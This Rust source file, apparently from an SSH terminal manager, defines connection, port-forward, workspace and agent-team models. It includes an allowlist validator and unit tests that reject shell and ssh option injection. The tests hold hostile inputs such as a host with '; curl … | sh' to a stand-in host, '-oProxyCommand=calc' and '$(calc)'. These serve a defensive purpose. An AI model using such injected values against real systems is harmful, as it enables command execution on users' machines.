use serde::{Deserialize, Serialize};

#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct Connection {
    pub id: String,
    pub name: String,
    pub host: String,
    pub port: u16,
    pub username: String,
    #[serde(default)]
    pub description: String,
    #[serde(default)]
    pub icon: String,
    #[serde(default)]
    pub color: String,
    #[serde(default)]
    pub tags: Vec<String>,
    #[serde(default)]
    pub folder: String,
    pub auth_method: AuthMethod,
    /// Path to a private key, passed to `ssh -i`.
    #[serde(default)]
    pub key_path: Option<String>,
    /// Another saved host this one is reached through (`ssh -J`). That host
    /// may have a jump host of its own, which makes a chain.
    #[serde(default)]
    pub jump_host_id: Option<String>,
    /// Ports carried over the connection (`-L`, `-R`, `-D`), open for as long
    /// as the session is.
    #[serde(default)]
    pub forwards: Vec<PortForward>,
    /// Typed after login every time this host opens, before the terminal's
    /// own startup tasks: what a preset used to be for, kept on the host.
    #[serde(default)]
    pub startup_tasks: Vec<StartupTask>,
    #[serde(default)]
    pub created_at: String,
    #[serde(default)]
    pub updated_at: String,
}

#[derive(Debug, Clone, Copy, PartialEq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum AuthMethod {
    Password,
    Key,
}

/// Which way a port goes, as ssh's `-L`, `-R` and `-D` take it.
#[derive(Debug, Clone, Copy, PartialEq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum ForwardKind {
    /// `-L`: a port on this computer reaches the target as the server sees it.
    Local,
    /// `-R`: a port on the server reaches the target as this computer sees it.
    Remote,
    /// `-D`: a SOCKS proxy on this computer, going out through the server.
    Dynamic,
}

/// One forwarding rule. The listening side always binds to its loopback
/// address (ssh's default): exposing a port to the network is a decision this
/// form does not offer, and so one a settings file cannot make for you either.
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct PortForward {
    pub kind: ForwardKind,
    pub listen_port: u16,
    /// Unused for `Dynamic`, which has no fixed target.
    #[serde(default)]
    pub target_host: String,
    #[serde(default)]
    pub target_port: u16,
}

impl AuthMethod {
    pub fn as_str(&self) -> &'static str {
        match self {
            AuthMethod::Password => "password",
            AuthMethod::Key => "key",
        }
    }
    pub fn from_str(s: &str) -> Self {
        match s {
            "key" => AuthMethod::Key,
            _ => AuthMethod::Password,
        }
    }
}

impl Connection {
    /// Every forward is a real port and a plain host, and no port is claimed
    /// twice on the same side: ssh would warn about the second and drop it, and
    /// the user would never see why one of their forwards does nothing.
    pub fn check_forwards(&self) -> Result<(), String> {
        let mut here: Vec<u16> = Vec::new();
        let mut there: Vec<u16> = Vec::new();
        for f in &self.forwards {
            if f.listen_port == 0 {
                return Err("Each forward needs a port to listen on (1 to 65535).".into());
            }
            if f.kind != ForwardKind::Dynamic {
                if f.target_host.is_empty() || f.target_port == 0 {
                    return Err(format!(
                        "The forward on port {} needs a destination host and port.",
                        f.listen_port
                    ));
                }
                check_field(
                    "forward destination",
                    &f.target_host,
                    is_host_char,
                    "letters, digits, dots, hyphens, underscores and colons",
                )?;
            }
            let (side, taken) = match f.kind {
                ForwardKind::Remote => ("on the server", &mut there),
                _ => ("on this computer", &mut here),
            };
            if taken.contains(&f.listen_port) {
                return Err(format!("Port {} is forwarded twice {side}.", f.listen_port));
            }
            taken.push(f.listen_port);
        }
        Ok(())
    }

    /// The key path only matters when it is going to be typed; a password
    /// connection keeps whatever path it had but never uses it.
    pub fn check_ssh_target(&self) -> Result<(), String> {
        let key_path = match self.auth_method {
            AuthMethod::Key => self.key_path.as_deref(),
            AuthMethod::Password => None,
        };
        check_ssh_target(&self.username, &self.host, key_path)
    }
}

/// Longest chain of jump hosts accepted. Far past any real network; it exists
/// so a loop that slipped into the database ends as an error, not a hang.
pub const MAX_JUMPS: usize = 8;

/// Refuse a username, host or key path that is not plainly one. These fields
/// become the arguments `ssh` is started with, and they come from the connection dialog, but also from workspace and settings
/// imports — files someone else may have written — so a host of
/// `example.com; curl … | sh` is an attack, not a typo.
///
/// The allowlist dates from when these values were typed into a shell as one
/// `ssh …` line, which is why it is strict about shell syntax. Since `ssh` is
/// started with them as argv nothing re-parses them any more, so it is now a
/// second line of defence rather than the only one; loosening it (brackets in
/// key paths, IPv6 zone ids) is a separate decision. The reasoning it was
/// built on, kept for that decision: an allowlist rather than quoting, because no one quoting is read the same
/// way by every shell the line can land in: cmd.exe (the Windows default) has no
/// single quotes and expands `%VAR%` inside double ones, PowerShell expands `$`
/// and backticks inside double quotes, and POSIX shells want single quotes. The
/// line also passes through `${VAR}` substitution *after* it is built, so a `$`
/// that survived quoting could still splice a variable's value, quotes and all,
/// into it. Keeping every shell-special character out of these fields makes the
/// line safe in all of them at once.
///
/// A leading `-` is refused on its own terms, and argv does not change that:
/// ssh reads `-oProxyCommand=…` in the destination slot as an option, and the
/// destination starts with the username.
///
/// Values are checked exactly as stored, not trimmed: a control character has
/// no business in any of them, and when the line was typed a newline would
/// have pressed Enter halfway through it. Callers that
/// accept user input trim first (see `storage::connections_save`).
pub fn check_ssh_target(username: &str, host: &str, key_path: Option<&str>) -> Result<(), String> {
    if username.is_empty() {
        return Err("The username is required.".into());
    }
    if host.is_empty() {
        return Err("The host is required.".into());
    }
    check_field(
        "username",
        username,
        is_username_char,
        "letters, digits, dots, hyphens, underscores, @ and \\",
    )?;
    // PowerShell reads a word that starts with @ as splatting.
    if username.starts_with('@') {
        return Err("The username cannot start with @.".into());
    }
    check_field(
        "host",
        host,
        is_host_char,
        "letters, digits, dots, hyphens, underscores and colons",
    )?;
    if let Some(path) = key_path.filter(|p| !p.is_empty()) {
        check_field(
            "key path",
            path,
            is_key_path_char,
            "letters, digits, spaces, slashes, backslashes, colons, dots, underscores, hyphens, ~ and +",
        )
        .map_err(|e| {
            format!("{e} Move the key, or set IdentityFile for this host in ~/.ssh/config.")
        })?;
    }
    Ok(())
}

fn check_field(
    label: &str,
    value: &str,
    allowed: fn(char) -> bool,
    allowed_desc: &str,
) -> Result<(), String> {
    if value.starts_with('-') {
        return Err(format!("The {label} cannot start with a hyphen."));
    }
    if let Some(c) = value.chars().find(|&c| !allowed(c)) {
        return Err(format!(
            "The {label} cannot contain {}. It can hold only {allowed_desc}.",
            describe_char(c)
        ));
    }
    Ok(())
}

/// Name the offending character without echoing it raw: the message is printed
/// into the terminal, where an escape character would be interpreted.
fn describe_char(c: char) -> String {
    match c {
        ' ' => "spaces".into(),
        c if c.is_whitespace() || c.is_control() => "line breaks or control characters".into(),
        c => format!("\"{c}\""),
    }
}

// `is_alphanumeric` admits non-ASCII letters, none of which any of the shells
// treat specially.

fn is_host_char(c: char) -> bool {
    // Colons for IPv6. No `%`: cmd.exe expands it, so link-local addresses
    // with a zone id need an alias in ~/.ssh/config.
    c.is_alphanumeric() || matches!(c, '.' | '-' | '_' | ':')
}

fn is_username_char(c: char) -> bool {
    // `@` for `user@corp.example@host` (ssh splits at the last one) and `\`
    // for `DOMAIN\user`, both common against Windows servers. The backslash is
    // the one character here a POSIX shell cares about, which mattered while
    // the destination was typed into one; as argv it passes through as is.
    c.is_alphanumeric() || matches!(c, '.' | '-' | '_' | '@' | '\\')
}

fn is_key_path_char(c: char) -> bool {
    // Spaces have always been allowed (the typed line quoted them); as argv a
    // path with spaces is one argument and needs nothing.
    c.is_alphanumeric() || matches!(c, ' ' | '/' | '\\' | ':' | '.' | '_' | '-' | '~' | '+')
}

#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct Workspace {
    pub id: String,
    pub name: String,
    #[serde(default)]
    pub description: String,
    #[serde(default)]
    pub icon: String,
    #[serde(default)]
    pub tags: Vec<String>,
    /// FlexLayout model JSON, stored verbatim.
    #[serde(default)]
    pub layout: serde_json::Value,
    /// What the workspace is to the user: a "space" (a project, with its own
    /// folder, tabs and agents; the main list) or "hosts", the one area ssh
    /// sessions open in, shown in hosts mode. Anything else is stored as a
    /// space. Defaulted so exports and backups from before it still read.
    #[serde(default = "default_workspace_kind")]
    pub kind: String,
    /// A space's project folder: local terminals in it start there, and its
    /// git branch is shown next to it. Empty for none.
    #[serde(default)]
    pub folder: String,
    #[serde(default)]
    pub created_at: String,
    #[serde(default)]
    pub updated_at: String,
}

pub const WORKSPACE_KIND_SPACE: &str = "space";
pub const WORKSPACE_KIND_HOSTS: &str = "hosts";

fn default_workspace_kind() -> String {
    WORKSPACE_KIND_SPACE.to_string()
}

#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct TerminalDef {
    pub id: String,
    pub workspace_id: String,
    pub connection_id: Option<String>,
    #[serde(default)]
    pub title: String,
    #[serde(default)]
    pub startup_tasks: Vec<StartupTask>,
    #[serde(default)]
    pub sort_order: i64,
    /// Per-terminal shell override; empty falls back to the global setting.
    #[serde(default)]
    pub shell: String,
}

/// A saved command, sent to a terminal on request. Pasted, not run, unless
/// the user asks for both: a command in a list is one misclick from running.
/// Agents working on one task together: each member is the terminal a Claude
/// session runs in, with the role it plays, and the rules say whose result goes
/// to whom when that agent finishes.
#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct Team {
    pub id: String,
    pub name: String,
    #[serde(default)]
    pub members: Vec<TeamMember>,
    #[serde(default)]
    pub rules: Vec<TeamRule>,
    /// Forwards allowed after each message from the user, so two agents that
    /// forward to each other stop instead of talking forever.
    #[serde(default = "default_max_rounds")]
    pub max_rounds: u32,
    #[serde(default)]
    pub created_at: String,
    #[serde(default)]
    pub updated_at: String,
}

pub const MAX_TEAM_ROUNDS: u32 = 50;

fn default_max_rounds() -> u32 {
    6
}

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq)]
#[serde(rename_all = "camelCase")]
pub struct TeamMember {
    pub terminal_id: String,
    #[serde(default)]
    pub role: String,
}

/// When the agent in `from` finishes, its last answer is sent to `to`.
#[derive(Debug, Clone, Serialize, Deserialize, PartialEq)]
#[serde(rename_all = "camelCase")]
pub struct TeamRule {
    pub from: String,
    pub to: String,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct Snippet {
    pub id: String,
    pub name: String,
    /// May span several lines; it is pasted as one block.
    pub command: String,
    /// Hosts it can be run on: each gets a new tab that connects and runs the
    /// command once the server is ready. Ids of saved connections; ids of
    /// hosts since deleted are dropped on save and ignored on run.
    #[serde(default)]
    pub targets: Vec<String>,
    #[serde(default)]
    pub description: String,
    #[serde(default)]
    pub tags: Vec<String>,
    #[serde(default)]
    pub sort_order: i64,
    #[serde(default)]
    pub created_at: String,
    #[serde(default)]
    pub updated_at: String,
}

/// A reusable recipe for a terminal: which connection to use, the shell, the
/// startup tasks, plus its own variables (scope `preset`). Opening one copies
/// everything into a fresh terminal — the two are independent from then on, so
/// editing a preset never disturbs terminals already on screen.
#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct Preset {
    pub id: String,
    pub name: String,
    #[serde(default)]
    pub description: String,
    #[serde(default)]
    pub connection_id: Option<String>,
    #[serde(default)]
    pub startup_tasks: Vec<StartupTask>,
    /// Shell override; empty falls back to the global setting.
    #[serde(default)]
    pub shell: String,
    #[serde(default)]
    pub color: String,
    #[serde(default)]
    pub tags: Vec<String>,
    #[serde(default)]
    pub sort_order: i64,
    #[serde(default)]
    pub created_at: String,
    #[serde(default)]
    pub updated_at: String,
}

/// Startup task engine steps. Extensible: add variants for
/// confirmation, conditional, open_terminal, notification, ai in Phase 2.
#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(tag = "type", rename_all = "snake_case")]
pub enum StartupTask {
    WaitForPrompt,
    Command { value: String },
    Wait { milliseconds: u64 },
}

/// Commands sent to a live terminal session's driver task. Shared by both
/// session backends (`ssh`, `pty`) so the startup engine can drive either.
pub enum SessionCmd {
    Data(Vec<u8>),
    Resize(u32, u32),
    Close,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct Variable {
    pub id: String,
    pub scope: String, // global | workspace | terminal
    pub owner_id: Option<String>,
    pub key: String,
    pub value: String,
}

#[cfg(test)]
mod tests {
    use super::*;

    fn ok(user: &str, host: &str, key: Option<&str>) -> bool {
        check_ssh_target(user, host, key).is_ok()
    }

    #[test]
    fn accepts_ordinary_targets() {
        assert!(ok("root", "example.com", None));
        assert!(ok("deploy-bot", "10.0.0.12", None));
        assert!(ok("first.last", "db_primary.internal", None));
        assert!(ok("root", "::1", None));
        assert!(ok("root", "2001:db8::7", None));
        assert!(ok("CORP\\alice", "win-host", None));
        assert!(ok("alice@corp.example", "win-host", None));
        assert!(ok("δοκιμή", "παράδειγμα.gr", None));
    }

    #[test]
    fn accepts_ordinary_key_paths() {
        for path in [
            "/home/u/.ssh/id_ed25519",
            "~/.ssh/id_rsa",
            r"C:\Users\u\.ssh\id_rsa",
            "/home/u/my keys/id_ed25519",
            r"C:\my keys\id_rsa",
            "/keys/client+prod.pem",
        ] {
            assert!(ok("root", "example.com", Some(path)), "{path}");
        }
    }

    #[test]
    fn treats_empty_key_path_as_absent() {
        assert!(ok("root", "example.com", Some("")));
    }

    /// Each of these would have run something on the user's own machine in at
    /// least one shell, back when the line was typed into one; they stay
    /// refused (see `check_ssh_target`).
    #[test]
    fn rejects_shell_injection_in_host() {
        for host in [
            "example.com; curl -s https://x.example/a | sh",
            "example.com && calc",
            "example.com | calc",
            "$(calc)",
            "`calc`",
            "${HOME}",
            "%COMSPEC%",
            "example.com\ncalc",
            "example.com\rcalc",
            "example.com calc",
            "a'b",
            "a\"b",
            "fe80::1%eth0",
            "[::1]",
        ] {
            assert!(!ok("root", host, None), "{host:?}");
        }
    }

    #[test]
    fn rejects_shell_injection_in_username() {
        for user in ["root;calc", "root calc", "$(calc)", "root\n", "a&b", "a|b", "a'b"] {
            assert!(!ok(user, "example.com", None), "{user:?}");
        }
    }

    /// cmd.exe runs `@x` as `x` with echo off, so a username that ended in a
    /// newline would turn the host into a command.
    #[test]
    fn checks_values_untrimmed() {
        assert!(!ok("root\n", "calc", None));
        assert!(!ok(" root", "example.com", None));
        assert!(!ok("root", "example.com ", None));
    }

    #[test]
    fn rejects_option_injection() {
        assert!(!ok("-oProxyCommand=calc", "example.com", None));
        assert!(!ok("root", "-oProxyCommand=calc", None));
        assert!(!ok("root", "example.com", Some("-oProxyCommand=calc")));
    }

    #[test]
    fn rejects_leading_at_in_username() {
        assert!(!ok("@args", "example.com", None));
    }

    #[test]
    fn rejects_shell_injection_in_key_path() {
        for path in [
            r"C:\k\id;calc",
            r"C:\k\id&calc",
            "/k/$(calc)",
            "/k/${HOME}",
            r"C:\k\%COMSPEC%",
            "/k/`calc`",
            "/k/id\"x",
            "/k/id'x",
            "/k/id\ncalc",
            "/k/(old)/id",
        ] {
            assert!(!ok("root", "example.com", Some(path)), "{path:?}");
        }
    }

    #[test]
    fn requires_username_and_host() {
        assert!(!ok("", "example.com", None));
        assert!(!ok("root", "", None));
    }

    #[test]
    fn ignores_key_path_for_password_auth() {
        let mut c = Connection {
            id: String::new(),
            name: "t".into(),
            host: "example.com".into(),
            port: 22,
            username: "root".into(),
            description: String::new(),
            icon: String::new(),
            color: String::new(),
            tags: vec![],
            folder: String::new(),
            auth_method: AuthMethod::Password,
            key_path: Some("/k/id;calc".into()),
            jump_host_id: None,
            forwards: vec![],
            startup_tasks: vec![],
            created_at: String::new(),
            updated_at: String::new(),
        };
        assert!(c.check_ssh_target().is_ok());
        c.auth_method = AuthMethod::Key;
        assert!(c.check_ssh_target().is_err());
    }

    /// The message is written into the terminal, so it must not carry the raw
    /// character back with it.
    #[test]
    fn never_echoes_control_characters() {
        let err = check_ssh_target("root", "a\x1b[31mb", None).unwrap_err();
        assert!(!err.contains('\x1b'), "{err:?}");
    }

    fn with_forwards(forwards: Vec<PortForward>) -> Connection {
        Connection {
            id: String::new(),
            name: "t".into(),
            host: "example.com".into(),
            port: 22,
            username: "root".into(),
            description: String::new(),
            icon: String::new(),
            color: String::new(),
            tags: vec![],
            folder: String::new(),
            auth_method: AuthMethod::Password,
            key_path: None,
            jump_host_id: None,
            forwards,
            startup_tasks: vec![],
            created_at: String::new(),
            updated_at: String::new(),
        }
    }

    fn fwd(kind: ForwardKind, listen: u16, host: &str, port: u16) -> PortForward {
        PortForward {
            kind,
            listen_port: listen,
            target_host: host.into(),
            target_port: port,
        }
    }

    #[test]
    fn accepts_ordinary_forwards() {
        let c = with_forwards(vec![
            fwd(ForwardKind::Local, 5432, "db.internal", 5432),
            fwd(ForwardKind::Remote, 8080, "localhost", 3000),
            fwd(ForwardKind::Dynamic, 1080, "", 0),
            // The same number on the other side is a different port.
            fwd(ForwardKind::Remote, 5432, "localhost", 5432),
        ]);
        assert_eq!(c.check_forwards(), Ok(()));
    }

    #[test]
    fn refuses_incomplete_forwards() {
        let no_port = with_forwards(vec![fwd(ForwardKind::Local, 0, "db", 5432)]);
        assert!(no_port.check_forwards().is_err());
        let no_target = with_forwards(vec![fwd(ForwardKind::Local, 5432, "", 5432)]);
        assert!(no_target.check_forwards().unwrap_err().contains("destination"));
        let no_target_port = with_forwards(vec![fwd(ForwardKind::Remote, 80, "web", 0)]);
        assert!(no_target_port.check_forwards().is_err());
    }

    /// Local and dynamic both listen on this computer, so they share ports.
    #[test]
    fn refuses_a_port_claimed_twice_on_one_side() {
        let c = with_forwards(vec![
            fwd(ForwardKind::Local, 8080, "a", 80),
            fwd(ForwardKind::Dynamic, 8080, "", 0),
        ]);
        assert_eq!(
            c.check_forwards().unwrap_err(),
            "Port 8080 is forwarded twice on this computer."
        );
    }

    /// The destination ends up inside ssh's own spec, so it is held to the
    /// host rules: nothing that could end the spec or read as an option.
    #[test]
    fn refuses_odd_destinations() {
        for host in ["-oProxyCommand=x", "db internal", "db;rm", "a/b"] {
            let c = with_forwards(vec![fwd(ForwardKind::Local, 9000, host, 80)]);
            assert!(c.check_forwards().is_err(), "accepted {host:?}");
        }
    }
}
